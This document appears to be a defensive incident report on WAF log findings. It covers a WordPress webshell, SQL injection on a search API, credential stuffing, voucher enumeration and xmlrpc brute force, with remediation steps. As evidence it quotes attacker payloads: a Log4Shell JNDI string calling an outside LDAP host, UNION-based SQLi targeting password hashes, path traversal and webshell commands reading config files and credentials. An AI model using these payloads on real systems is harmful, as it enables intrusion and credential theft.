Findings:

### Webshell on WordPress origin: (High)
- **What:** `/blog/wp-content/uploads/2026/07/cache.php?c=<cmd>` is a PHP webshell in the uploads dir. It gives remote command execution as `www-data`.
- **Evidence:**
  - 16 requests, all `allow`/200, from 198.51.100.210-211 (AS64504, RU), 07-07 01:28 to 07-13 18:50.
  - `c=id` → `uid=33(www-data)`.
  - `c=uname -a` → `Linux blog-01`.
  - `cat ../../../wp-config.php` → `DB_PASSWORD` (3×).
  - `c=env` → `AWS_ACCESS_KEY_ID=...` (3×).
  - 3 POSTs returned `binary upload accepted`, 
- **Why not stopped:** Rule #18 only blocks `.php` outside `/blog/`. Nothing blocks PHP execution under `uploads/`.
- **Severity reason:** Credential Leak and shell access to the box
 * **Beyond WAF**
    - Use IAM instance role for any AWS releated acess,
    - Revoke the leaked AWS key, review its CloudTrail activity.
    - Rotate the WP DB password, WP user passwords and salts.

### F2. SQL injection on `/api/v1/search`: High, not stopped on API
- **What:** One actor sends SQLi, path traversal and Log4Shell (JNDI) payloads in `q=`. The UA is `${jndi:ldap://203.0.113.200:1389/ua}`.
- **Evidence:** 46 requests from 203.0.113.200 (AS64502, DE), 07-09 to 07-12.

  | Payload | Response | n | Verdict |
  |---|---|---|---|
  | `' UNION SELECT email,password_hash FROM users--` | 500 `column count mismatch` | 12 | **Injectable.** Attacker is tuning the column count |
  | `' OR '1'='1` | 500 `syntax error at or near "OR"` | 6 | Injectable; Postgres error leaked to the client |
  | `../../../etc/passwd` | 200 `empty result` | 11 | Failed |
  | same payloads on `www/blog/` | 403 Managed Ruleset | 10 | Blocked |

- **Why not stopped:** All 36 API hits are `skip` by rule **#2 "Skip WAF for API"**, which skips `http_request_firewall_managed`. The same payloads were blocked on `/blog/`, which proves the skip is the gap.
- **Severity reason:** Confirmed injectable, and the target is `users.password_hash`. That is a one-step path to a full user dump.
- **Beyond WAF:**
  - Fix the code with parameterised queries.
  - Stop leaking DB errors to clients.

### F3. Credential stuffing on `/api/v1/auth/login`: High, not stopped
- **What:** A distributed credential-stuffing attack from a botnet or proxy pool. It stays under the per-IP rate limit.
- **Evidence:**
  - 900 requests from **60 IPs, 198.51.100.100-159, all AS64501**. The geo spread (IN/US/TR/ID/BR) is fake diversity.
  - Same stale UA on every request: `Chrome/109.0`.
  - Burst from 07-10 13:00 to 14:06.
  - Max **4 req/min per IP**, against a 30/min limit.
  - 896 returned 401. **4 returned 200 (account takeover):**
    - 13:20:55 from .102
    - 13:38:30 from .140
    - 13:39:12 from .138
    - 14:00:17 from .139
- **Why not stopped:** The rate limit counts per IP (and per colo). A distributed attack never reaches the threshold.
- **Severity reason:** Successful ATO at about 0.4% success. The full, unsampled run will have compromised more accounts.
- **Beyond WAF:**
  - Find the 4 accounts in app logs. Revoke their sessions and tokens and force password resets.
  - Notify the affected users.
  - Add low rate limit count for login endpoints
  - Alert on the login failure ratio.

### F4. Voucher enumeration on `/api/v2/vouchers/check`: High, not stopped
- **What:** Brute-force enumeration of voucher codes. This endpoint has **no rate limit**; the only rate-limit rule covers `/api/v1/auth/`.
- **Evidence:**
  - 640 requests from **198.51.100.77** (AS64503, SG), UA `python-httpx/0.27.0`, 07-10 to 07-13.
  - It's low and slow: at most 3 req/min, around the clock.
  - 510 returned `{"valid": false}` and **130 returned `{"valid": true}`**. A 20% hit rate means the code space is weak.
- **Why not stopped:** No rate limit on the path, and rule #4's UA list doesn't include `python-httpx`.
- **Severity reason:** Direct revenue loss. 130 codes are already harvested and resellable.
- **Beyond WAF:**
  - Invalidate the codes this IP validated (from app logs).
  - Use at least 64-bit random codes.
  - Require auth to check a code, with per-account attempt limits.

### F5. WordPress login brute force: Medium, not stopped
- **Evidence:**
  - 260 `POST /blog/wp-login.php` from 203.0.113.45-46 (AS64500, NL), UA `Firefox/115.0`, 07-08 to 07-13. All returned `incorrect password`.
  - The same IPs' 12 GETs got `managed_challenge` and never solved it.
- **Why not stopped:** Rule #13 only matches `method eq "GET"`. The bot skips the page and POSTs credentials directly.
- **Severity reason:** No success yet, but a WP admin login equals RCE (see F1).
- **Beyond WAF:** WP 2FA and strong passwords. Put `wp-admin`/`wp-login` behind Cloudflare Access instead of an IP allowlist, since marketing also works from home (Task 5).

### F6. WordPress xmlrpc multicall brute force: Medium, not stopped
- **Evidence:**
  - 150 `POST /blog/xmlrpc.php` from the same actor as F5, 07-08 to 07-13.
  - Each request is `system.multicall` with about 500 `wp.getUsersBlogs` calls, so about **75k password guesses** in total. All returned `faultCode 403`.
- **Why not stopped:** Rule #3 "Block xmlrpc" is `enabled = false` (since 2026-06-26, "marketing plugin needs it").
- **Severity reason:** Amplifies F5 by 500× per request and evades request-based rate limits. No success yet.
- **Beyond WAF:** Identify the plugin that needs xmlrpc. Then either allowlist only that client, or disable xmlrpc in WordPress.

### F7. Recon scanners: Low, stopped
- **Evidence:**
  - 30 `zgrab` requests from about 20 IPs in 203.0.113.0/24, on cloud ASNs 16509, 14061 and 396982.
  - Paths probed: `/.env`, `/api/.env`, `/.git/config`, `/phpinfo.php`, `/blog/wp-config.php.bak`, `/api/v0/users`.
  - All were blocked by rules #7, #8, #15 and #18.
- **Severity reason:** Internet background noise, already mitigated.



### Blind spots
- Direct-to-origin traffic (ALB hostname, WP public IP 198.51.100.40) bypasses Cloudflare and isn't logged here (Task 5). F1's initial access may have come that way.
- This is a sample, so the real volume is higher.
